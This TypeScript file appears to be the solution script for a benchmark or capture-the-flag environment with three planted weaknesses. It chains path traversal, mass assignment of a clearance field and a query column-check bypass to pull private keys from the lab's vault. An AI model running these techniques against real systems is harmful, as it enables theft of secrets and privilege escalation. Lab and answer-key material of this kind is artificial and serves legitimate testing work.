// The Tendrelo vault, tiers 1 to 3. Three planted weaknesses, seven requests, claimed in order, each
// one answered before the next is sent, and the process exits when the last answer arrives.
//
// Wire bytes are target + body + 64 per request, so every target and body below is written to be the
// shortest form that works: no index read, no health probe, compact JSON, one-character display name,
// the shortest unique condition and column names in the query.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');
const root: string = base;

// One request, one answer, nothing run in parallel: the sequence depends only on the vault's replies,
// so a replay of the same instance sends the same requests in the same order.
async function send(target: string, body?: string): Promise<any> {
  const res = await fetch(
    root + target,
    body === undefined
      ? undefined
      : { method: 'POST', headers: { 'content-type': 'application/json' }, body },
  );
  const answer: any = await res.json();
  if (!res.ok) throw new Error(target + ': ' + res.status + ' ' + JSON.stringify(answer));
  return answer;
}

// 71 bytes when the WIF is 52 characters; a WIF is shorter on the wire than its 64-character hex form.
async function claim(tier: number, key: string): Promise<any> {
  return await send('/v1/claim', JSON.stringify({ tier, key }));
}

// Tier 1, path traversal: the file API checks the public/ prefix and only then normalizes, so a `..`
// segment walks up into keys/. The stored file ends in a newline, which is not base58: trim it or the
// claim is refused 400 and the tier is lost.
const file1 = await send('/v1/files?name=public/../keys/tier-01.wif');
await claim(1, String(file1.text).trim());

// Tier 2, mass assignment: the account route copies every body field onto the account, so clearance
// rides along with the display name the route insists on. 44-byte body.
await send('/v1/account', JSON.stringify({ display_name: 'a', clearance: 'custodian' }));
const sealed = await send('/v1/custody/sealed');
await claim(2, String(sealed.sealed.wif));

// Tier 3, an incomplete column check: only the first shown column is checked against the visible list
// and every shown column is returned, so `_sealed` rides behind a visible one. Only the treasury-desk
// row holds it, and plan="custody" is the shortest condition that reaches it alone. The tokenizer ends a
// text literal at its closing quote, so no space is needed before `show`: query 51 chars, body 61 bytes.
const q = 'find accounts where plan="custody"show plan,_sealed';
const found = await send('/v1/query', JSON.stringify({ q }));
await claim(3, String(found.rows[0]._sealed));

// Done. Exit explicitly so a lingering keep-alive socket cannot hold the process past the trial.
process.exit(0);
